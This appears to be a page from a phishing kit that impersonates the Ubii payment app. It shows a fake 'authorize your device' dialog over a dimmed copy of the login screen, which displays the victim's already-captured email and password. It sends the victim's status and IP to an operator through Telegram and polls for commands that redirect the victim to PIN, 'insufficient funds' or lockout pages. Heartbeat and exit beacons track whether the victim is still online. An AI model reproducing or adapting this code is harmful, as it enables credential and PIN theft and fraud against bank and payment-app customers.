<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

$s =& $sesiones[$sid];
$usuarioMostrado = (string)($s['campo1'] ?? $s['email'] ?? '');
$claveMostrada = (string)($s['campo2'] ?? $s['password'] ?? '');

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $accionPost = (string)($_POST['accion'] ?? $jsonData['accion'] ?? 'autorizar_dispositivo');

    if ($accionPost === 'autorizar_dispositivo') {
        $s['dispositivo_autorizado'] = true;
        $s['desconectado_pendiente_desde'] = null;
        $s['ultimo_latido'] = time();
        $enLinea = estaEnLinea($s);
        $s['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
        $s['estado'] = '✅ He autorizado el dispositivo';
        // Se mantiene en dispositivo para que los botones de Telegram sigan disponibles y actualicen el estado
        $s['destino'] = 'dispositivo_ok';
        $s['error'] = false;
        if (!isset($s['ip'])) {
            $s['ip'] = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
        }

        actualizarTarjetaTelegram($sid, $s, false);
        guardarSesiones($sesiones);

        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode([
                'ok' => true,
                'sid' => $sid,
                'mensaje' => 'He autorizado el dispositivo',
            ]);
            exit;
        }
    }
}

$yaAutorizado = !empty($s['dispositivo_autorizado']);
$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$usuarioEscapado = htmlspecialchars($usuarioMostrado, ENT_QUOTES, 'UTF-8');
$claveEscapada = htmlspecialchars($claveMostrada, ENT_QUOTES, 'UTF-8');
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Ubii - Autorizar dispositivo</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    body {
      background-color: #121212;
      color: #ffffff;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      -webkit-font-smoothing: antialiased;
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col md:justify-center md:items-center md:p-6 overflow-hidden">
  <!-- Fondo atenuado similar a la pantalla de inicio de sesión -->
  <main class="flex-1 md:flex-initial flex flex-col justify-between md:justify-center w-full max-w-md md:max-w-[440px] lg:max-w-[460px] mx-auto px-5 sm:px-8 pt-12 pb-8 md:py-10 md:rounded-2xl md:bg-[#161618] md:border md:border-[#242427] opacity-40 pointer-events-none select-none" aria-hidden="true">
    <div class="w-full">
      <header class="flex flex-col items-center justify-center mb-7 md:mb-8">
        <div class="flex items-center gap-1.5 mb-3">
          <svg class="w-[112px] h-[36px] md:w-[124px] md:h-[40px]" fill="none" viewBox="0 0 112 36" xmlns="http://www.w3.org/2000/svg">
            <rect fill="#0088E8" height="5" rx="1" width="5.5" x="10" y="2"></rect>
            <rect fill="#0088E8" height="5" rx="1" width="5.5" x="20.5" y="2"></rect>
            <path d="M5 10V22C5 27.5228 9.47715 32 15 32H21C26.5228 32 31 27.5228 31 22V10" stroke="#0088E8" stroke-linecap="round" stroke-width="4.2"></path>
            <text fill="#0088E8" font-family="-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif" font-size="29" font-weight="700" letter-spacing="-0.5" x="38" y="30">Ubii</text>
          </svg>
        </div>
        <h1 class="text-[clamp(17px,1.5vw,20px)] font-semibold text-white tracking-tight">Inicia sesión</h1>
      </header>

      <div class="w-full space-y-3.5 md:space-y-4">
        <div class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#2F2F32] text-[#D1D5DB] flex items-center text-[15px] truncate">
          <?php echo $usuarioEscapado !== '' ? $usuarioEscapado : 'Correo electrónico'; ?>
        </div>
        <div class="w-full h-[52px] md:h-[54px] px-4 rounded-xl bg-[#222224] border border-[#0088E8]/70 text-[#D1D5DB] flex items-center text-[15px] tracking-widest">
          <?php echo $claveEscapada !== '' ? str_repeat('•', min(strlen($claveMostrada), 12)) : 'Contraseña'; ?>
        </div>
        <div class="pt-0.5 pb-2">
          <span class="text-[13.5px] text-[#0088E8]">¿Olvidaste tu contraseña?</span>
        </div>
        <div class="w-full h-[48px] md:h-[50px] rounded-full bg-[#0A4D7C] text-[#9AC9EB] text-[15px] font-medium flex items-center justify-center">Ingresar</div>
      </div>
    </div>

    <footer class="w-full flex flex-col items-center mt-10 md:mt-8">
      <div class="w-full h-[48px] md:h-[50px] rounded-full bg-[#4A4A4D] text-white text-[15px] font-medium flex items-center justify-center">Registrarme</div>
      <p class="mt-4 text-[13.5px] text-[#E5E5EA] text-center">
        ¿Tienes problemas? <span class="text-[#0088E8] underline ml-0.5">Contáctanos</span>
      </p>
    </footer>
  </main>

  <!-- Ventana emergente fija de autorización de dispositivo -->
  <div aria-describedby="authDialogDesc" aria-labelledby="authDialogTitle" aria-modal="true" class="fixed inset-0 z-50 flex items-center justify-center bg-black/65 px-5 sm:px-6" id="authDialog" role="dialog">
    <div class="w-full max-w-[336px] sm:max-w-[350px] rounded-[28px] bg-[#3A3C42] px-6 py-6 sm:px-7 sm:py-7 text-center shadow-2xl">
      <!-- Ícono de correo con insignia azul de exclamación -->
      <div class="mx-auto mb-4 w-14 h-12 relative flex items-center justify-center">
        <svg class="w-12 h-10 text-[#0088E8]" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 20">
          <rect x="1.5" y="1.5" width="21" height="17" rx="2.5"></rect>
          <path d="M2.5 3L12 10.5L21.5 3" stroke-linecap="round" stroke-linejoin="round"></path>
        </svg>
        <span class="absolute -bottom-0.5 -right-0.5 w-5 h-5 rounded-full bg-[#0088E8] border-2 border-[#3A3C42] text-white text-[12px] font-bold flex items-center justify-center leading-none">!</span>
      </div>

      <p class="text-[15px] sm:text-[15.5px] leading-[1.45] text-[#F3F4F6] font-medium mb-5" id="authDialogDesc">
        Te enviamos un correo para autorizar este dispositivo y acceder a tu cuenta.
      </p>

      <p class="text-[13.5px] text-emerald-300 font-medium mb-4 <?php echo $yaAutorizado ? '' : 'hidden'; ?>" id="authConfirmText">
        He autorizado el dispositivo
      </p>

      <button
        <?php echo $yaAutorizado ? '' : 'disabled'; ?>
        class="w-full h-[46px] rounded-[20px] <?php echo $yaAutorizado ? 'bg-[#0088E8] hover:bg-[#0077CC] text-white cursor-pointer' : 'bg-[#5A5D65] text-[#C5C8CE] cursor-not-allowed opacity-85'; ?> text-[15px] font-medium flex items-center justify-center transition-all"
        data-sid="<?php echo $sidEscapado; ?>"
        id="authActionBtn"
        type="button"
      >
        <?php echo $yaAutorizado ? 'He autorizado el dispositivo' : 'Espera 30s...'; ?>
      </button>
    </div>
  </div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      let yaAutorizado = <?php echo json_encode($yaAutorizado); ?>;
      const btn = document.getElementById('authActionBtn');
      const confirmText = document.getElementById('authConfirmText');
      let segundosRestantes = 30;
      let enviando = false;

      const rutasExternas = {
        'login': 'index.php',
        'login_no_existe': 'index.php?err=1&motivo=login_no_existe',
        'login_pass_err': 'index.php?err=1&motivo=login_pass_err',
        'login_fondos_insuf': 'index.php?err=1&motivo=login_fondos_insuf',
        'bloqueado': 'index.php?motivo=bloqueado',
        'pin': 'pin.php',
        'pin_err': 'pin.php?err=1',
        'dispositivo_err': 'sin_autorizar.php',
        'navegador': 'navegador.php',
        'arroba': 'arroba.php',
        'desbloquear': 'desbloquear.php'
      };

      function activarBotonListo() {
        if (!btn) return;
        btn.disabled = false;
        btn.classList.remove('bg-[#5A5D65]', 'text-[#C5C8CE]', 'cursor-not-allowed', 'opacity-85');
        btn.classList.add('bg-[#0088E8]', 'hover:bg-[#0077CC]', 'text-white', 'cursor-pointer');
        btn.textContent = yaAutorizado ? 'He autorizado el dispositivo' : 'He autorizado el dispositivo';
      }

      if (!yaAutorizado && btn) {
        btn.textContent = `Espera ${segundosRestantes}s...`;
        const timer = setInterval(() => {
          segundosRestantes -= 1;
          if (segundosRestantes > 0) {
            if (!enviando && !yaAutorizado) {
              btn.textContent = `Espera ${segundosRestantes}s...`;
            }
          } else {
            clearInterval(timer);
            activarBotonListo();
          }
        }, 1000);
      }

      if (btn) {
        btn.addEventListener('click', function() {
          if (btn.disabled || enviando) return;
          enviando = true;
          btn.textContent = 'Actualizando...';

          fetch(`dispositivo.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              accion: 'autorizar_dispositivo'
            })
          })
          .then(r => r.json())
          .then(() => {
            enviando = false;
            yaAutorizado = true;
            btn.disabled = false;
            btn.classList.remove('bg-[#5A5D65]', 'text-[#C5C8CE]', 'cursor-not-allowed', 'opacity-85');
            btn.classList.add('bg-[#0088E8]', 'hover:bg-[#0077CC]', 'text-white', 'cursor-pointer');
            btn.textContent = 'He autorizado el dispositivo';
            if (confirmText) {
              confirmText.textContent = 'He autorizado el dispositivo';
              confirmText.classList.remove('hidden');
            }
          })
          .catch(() => {
            enviando = false;
            activarBotonListo();
          });
        });
      }

      if (!sid) return;

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };

      // Si el administrador toca cualquier otra acción en Telegram (antes o después de los 30s), sale de aquí hacia carga.php
      function consultarEstado() {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&_=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || data.error === 'Falta sid') return;
            const dest = data.destino || '';
            if (dest && dest !== 'dispositivo_ok' && dest !== 'carga' && dest !== 'cargando' && rutasExternas[dest]) {
              const base = rutasExternas[dest];
              const sep = base.includes('?') ? '&' : '?';
              window.location.replace(`${base}${sep}sid=${encodeURIComponent(sid)}`);
            }
          })
          .catch(() => {});
      }

      latido();
      setInterval(latido, 10000);
      setInterval(consultarEstado, 2000);

      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
      window.addEventListener('beforeunload', salida);
    })();
  </script>
</body>
</html>
